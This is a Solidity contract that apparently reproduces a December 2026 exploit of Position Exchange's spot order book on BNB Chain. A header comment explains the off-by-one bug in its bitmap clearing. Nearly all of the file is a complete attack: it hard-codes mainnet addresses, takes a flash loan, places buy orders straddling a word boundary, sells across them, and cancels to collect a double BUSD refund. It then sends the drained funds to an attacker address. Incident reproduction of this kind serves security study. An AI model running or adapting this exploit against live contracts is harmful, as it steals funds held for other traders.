// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.27;

// Playground reproduction of the 2026-12-16 Position Exchange incident (BNB Chain).
// Same calls as the Foundry suite, with no cheats: a no-fee Lista Moolah flash loan
// supplies the 1,200 USDT working capital, so the contract starts empty and the BUSD
// left after the loan is pulled back is the profit.
//
// Position Exchange's spot order book marks one bit per price step (pip). A taker that
// eats a whole pip clears the consumed range with unsetBitsRange(first, last), which
// shifts both ends up by one before it masks. When the lowest swept pip is the last pip
// of a word (first = 256*n, last = 256*n - 1) it clears only bit 0 of word n and leaves
// bit 255 of word n-1 set: the only fill record. The attacker buys at the last pip of a word
// and at the first pip of the next, sells across the boundary to take both, then calls
// cancelAllLimitOrder(): the filled buy still reads as resting, so its BUSD is refunded a
// second time, draining the BUSD the PairManager held for other traders.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface IPancakeRouter {
    function swapExactTokensForTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external returns (uint256[] memory);
}

interface ISpotHouse {
    enum Side {
        BUY,
        SELL
    }

    function openLimitOrder(address pairManager, Side side, uint256 quantity, uint128 pip) external payable;
    function cancelLimitOrder(address pairManager, uint64 orderIdx, uint128 pip) external;
    function cancelAllLimitOrder(address pairManager) external;
}

contract Exploit {
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IERC20 constant BUSD = IERC20(0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56);
    IMoolah constant MOOLAH = IMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
    IPancakeRouter constant ROUTER = IPancakeRouter(0x10ED43C718714eb63d5aA57B78B54704E256024E);
    ISpotHouse constant SPOT_HOUSE = ISpotHouse(0xFC7272905E92f00e90cF3DF0b6F95A25230bd86C);
    address constant PAIR_MANAGER = 0x18da82E287Dc9F684E437c55448F2AF9EEED29d7; // base USDT, quote BUSD

    uint256 constant LOAN = 1200 ether;
    uint256 constant TO_BUSD = 800 ether;
    uint128 constant BOUNDARY_PIP = 4400 * 256; // word 4,400 starts at this pip
    uint256 constant ASKS_BELOW = 185_092_113_104_240_167; // size for buying the asks below pip 100,100
    uint256 constant BUY_SIZE = 69_383_931_208_805_339_180; // PairManager's BUSD / (11.26399 * 0.998)
    uint256 constant SMALL_BUY = 0.001 ether;

    function run() external payable {
        USDT.approve(address(MOOLAH), type(uint256).max);
        USDT.approve(address(ROUTER), type(uint256).max);
        BUSD.approve(address(ROUTER), type(uint256).max);
        USDT.approve(address(SPOT_HOUSE), type(uint256).max);
        BUSD.approve(address(SPOT_HOUSE), type(uint256).max);
        MOOLAH.flashLoan(address(USDT), LOAN, "");
        BUSD.transfer(ATTACKER, BUSD.balanceOf(address(this)));
    }

    function onMoolahFlashLoan(uint256, bytes calldata) external {
        // Turn 800 of the borrowed USDT into BUSD, the quote token the buys are paid in.
        swap(address(USDT), address(BUSD), TO_BUSD);

        // 1. Clear the asks: park 1 USDT in the PairManager with an own ask, buy the asks below,
        //    send the USDT received back, and take the 1 USDT out again.
        SPOT_HOUSE.openLimitOrder(PAIR_MANAGER, ISpotHouse.Side.SELL, 1 ether, 100_100);
        uint256 usdt = USDT.balanceOf(address(this));
        SPOT_HOUSE.openLimitOrder(PAIR_MANAGER, ISpotHouse.Side.BUY, ASKS_BELOW, 100_099);
        USDT.transfer(PAIR_MANAGER, USDT.balanceOf(address(this)) - usdt);
        SPOT_HOUSE.cancelLimitOrder(PAIR_MANAGER, 0, 100_100);

        // 2. With no ask left, a 1 wei buy one pip above the word boundary makes it the current price.
        SPOT_HOUSE.openLimitOrder(PAIR_MANAGER, ISpotHouse.Side.BUY, 1, BOUNDARY_PIP + 1);
        SPOT_HOUSE.cancelLimitOrder(PAIR_MANAGER, 1, BOUNDARY_PIP + 1);

        // 3. Two buys on either side of the boundary, then one sell that takes both.
        SPOT_HOUSE.openLimitOrder(PAIR_MANAGER, ISpotHouse.Side.BUY, BUY_SIZE, BOUNDARY_PIP - 1);
        SPOT_HOUSE.openLimitOrder(PAIR_MANAGER, ISpotHouse.Side.BUY, SMALL_BUY, BOUNDARY_PIP);
        SPOT_HOUSE.openLimitOrder(PAIR_MANAGER, ISpotHouse.Side.SELL, BUY_SIZE + 2 * SMALL_BUY, BOUNDARY_PIP - 2);

        // 4. The sell took both buys, but the buy at BOUNDARY_PIP - 1 still reads as resting and
        //    unfilled, so cancelAllLimitOrder() pays its BUSD out a second time.
        SPOT_HOUSE.cancelAllLimitOrder(PAIR_MANAGER);

        // 5. Swap enough BUSD back to repay the loan (the shortfall plus 0.5%, as the attack did).
        swap(address(BUSD), address(USDT), (LOAN - USDT.balanceOf(address(this))) * 1005 / 1000);
    }

    function swap(address from, address to, uint256 amount) internal {
        address[] memory path = new address[](2);
        path[0] = from;
        path[1] = to;
        ROUTER.swapExactTokensForTokens(amount, 0, path, address(this), block.timestamp);
    }
}
